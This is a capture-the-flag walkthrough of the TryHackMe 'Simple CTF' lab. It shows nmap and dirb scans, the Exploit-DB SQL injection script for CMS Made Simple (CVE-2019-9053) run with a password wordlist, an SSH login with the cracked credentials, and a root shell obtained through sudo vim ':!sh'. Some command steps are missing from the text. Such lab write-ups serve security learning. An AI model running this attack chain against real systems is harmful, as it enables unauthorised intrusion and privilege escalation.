Simple CTF
TryHackMe | Simple CTF
Beginner level ctf
https://tryhackme.com/room/easyctf

We will run nmap to find what services are running.

root@ip-10-10-99-175:~# nmap -sV -sC 10.10.45.111

Starting Nmap 7.60 ( https://nmap.org/ ) at 2022-09-17 06:22 BST
Nmap scan report for ip-10-10-45-111.eu-west-1.compute.internal (10.10.45.111)
Host is up (0.00046s latency).
Not shown: 997 filtered ports
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Can't get directory listing: TIMEOUT
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to ::ffff:10.10.99.175
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.3 - secure, fast, stable
|End of status
80/tcp   open  http    Apache httpd 2.4.18 ((Ubuntu))
| http-robots.txt: 2 disallowed entries
|/ /openemr-5_0_1_3
|_http-server-header: Apache/2.4.18 (Ubuntu)
|http-title: Apache2 Ubuntu Default Page: It works
2222/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 29:42:69:14:9e:ca:d9:17:98:8c:27:72:3a:cd:a9:23 (RSA)
|   256 9b:d1:65:07:51:08:00:61:98:de:95:ed:3a:e3:81:1c (ECDSA)
|  256 12:65:1b:61:cf:4d:e5:75:fe:f4:e8:d4:6e:10:2a:f6 (EdDSA)
MAC Address: 02:3C:FD:1B:3B:51 (Unknown)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 51.29 seconds

![Untitled 1](https://user-images.githubusercontent.com/113470471/219182558-1620c078-ee19-4f90-a622-9aaf98acc2fb.png)

We see 2 services running under port 1000(vsftpd 3.0.3 and Apache httpd 2.4.18 ((Ubuntu)). The higher port is running SSH. We search for subdirectories using dirb.

root@ip-10-10-99-175:~# dirb http://10.10.45.111/ /usr/share/dirb/wordlists/common.txt
DIRB v2.22
By The Dark Raver

START_TIME: Sat Sep 17 06:35:06 2022
URL_BASE: http://10.10.45.111/
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt

GENERATED WORDS: 4612

    --- Scanning URL: http://10.10.45.111/ ----

    http://10.10.45.111/index.html (CODE:200|SIZE:11321)

    http://10.10.45.111/robots.txt (CODE:200|SIZE:929)

    http://10.10.45.111/server-status (CODE:403|SIZE:300)
    ==> DIRECTORY: http://10.10.45.111/simple/

    --- Entering directory: http://10.10.45.111/simple/ ----
    ==> DIRECTORY: http://10.10.45.111/simple/admin/
    ==> DIRECTORY: http://10.10.45.111/simple/assets/
    ==> DIRECTORY: http://10.10.45.111/simple/doc/

    http://10.10.45.111/simple/index.php (CODE:200|SIZE:19913)
    ==> DIRECTORY: http://10.10.45.111/simple/lib/
    ==> DIRECTORY: http://10.10.45.111/simple/modules/
    ==> DIRECTORY: http://10.10.45.111/simple/tmp/
    ==> DIRECTORY: http://10.10.45.111/simple/uploads/
![Untitled 4](https://user-images.githubusercontent.com/113470471/219182995-9bcf7a5a-cfa7-4493-a0aa-6b68d4ac2397.png)

 We found a directory /simple. We can visit the IP address in the browser to view the web application. We see it’s running so we can search for an exploit.

We search got the CMSMS 2.2.8 exploit. Exploit Database provides us with the CVE 2018-9053.
Offensive Security's Exploit Database Archive
CMS Made Simple < 2.2.10 - SQL Injection. CVE-2019-9053 . webapps exploit for PHP platform
https://www.exploit-db.com/exploits/46635

We see this is a SQLi vulnerability. We need to use the exploit to get the password. Let’s find it using searchsploit.

root@ip-10-10-99-175:~# searchsploit cms made simple 2.2.8
[i] Found (#2): /opt/searchsploit/files_exploits.csv
[i] To remove this message, please edit "/opt/searchsploit/.searchsploit_rc" for "files_exploits.csv" (package_array: exploitdb)

[i] Found (#2): /opt/searchsploit/files_shellcodes.csv
[i] To remove this message, please edit "/opt/searchsploit/.searchsploit_rc" for "files_shellcodes.csv" (package_array: exploitdb)

Exploit Title                                                        |  Path

CMS Made Simple < 2.2.10 - SQL Injection                              | php/webapps/46635.py

Shellcodes: No Results

We copy file to our computer and view it.

root@ip-10-10-99-175:~# searchsploit -m [46635.py](http://46635.py/)

We see how the exploit should be ran

print "[+] Specify an url target"
print "[+] Example usage (no cracking password): [exploit.py](http://exploit.py/) -u http://target-uri/"
print "[+] Example usage (with cracking password): [exploit.py](http://exploit.py/) -u http://target-uri/ --crack -w /path-wordlist”
print "[+] Setup the variable TIME with an appropriate time, because this sql injection is a time based.”
exit()

So let’s run the exploit. It tells us we need to install requests. 

We do so by

Now we can run it 

python2.7 46635.py -u [http://10.10.45.111/simple](http://10.10.45.111/stmple) --crack -w /usr/share/wordlists/SecLists/Passwords/Common-Credentials/best110.txt

Now we need to install termcolor

sudo apt install python-pip -y
python2.7 -m pip install termcolor

We let the exploit run and we get an email, username and password.



Now that we have a username and password we can use SSH to access the victim computer.

root@ip-10-10-99-175:~# ssh [mitch@10.10.45.111](mailto:mitch@10.10.45.111) -p 2222
The authenticity of host '[10.10.45.111]:2222 ([10.10.45.111]:2222)' can't be established.
ECDSA key fingerprint is SHA256:Fce5J4GBLgx1+iaSMBjO+NFKOjZvL5LOVF5/jc0kwt8.
Are you sure you want to continue connecting (yes/no)? yes
Warning: Permanently added '[10.10.45.111]:2222' (ECDSA) to the list of known hosts.
[mitch@10.10.45.111](mailto:mitch@10.10.45.111)'s password:
Welcome to Ubuntu 16.04.6 LTS (GNU/Linux 4.15.0-58-generic i686)

    Documentation: https://help.ubuntu.com/

    Management: https://landscape.canonical.com/

    Support: https://ubuntu.com/advantage

0 packages can be updated.
0 updates are security updates.

Last login: Mon Aug 19 18:13:41 2019 from 192.168.0.190

We are logged in as mitch. We can navigate the system to find the flag.

To find the other user in the home directory

We can see which commands we can run as root by


We see that vim is accessible. Through research we find that we can run a shell command (amongst others) in vim by using :!sh
How to access shell or run external commands from within Vim
Vim, as you might already know, is a feature-packed and powerful editor. Here at HowtoForge, we've written several tutorials on Vim, covering its basic usage, plugins, as well as some other useful features. But given the sea of features Vim offers, we always find something useful to share with our readership.
https://www.howtoforge.com/tutorial/how-to-access-shell-or-run-external-commands-from-within-vim/

Let’s try to get root by running the shell command. Create a shell file and 

We see the # prompt meaning we have root! Let’s get the flag.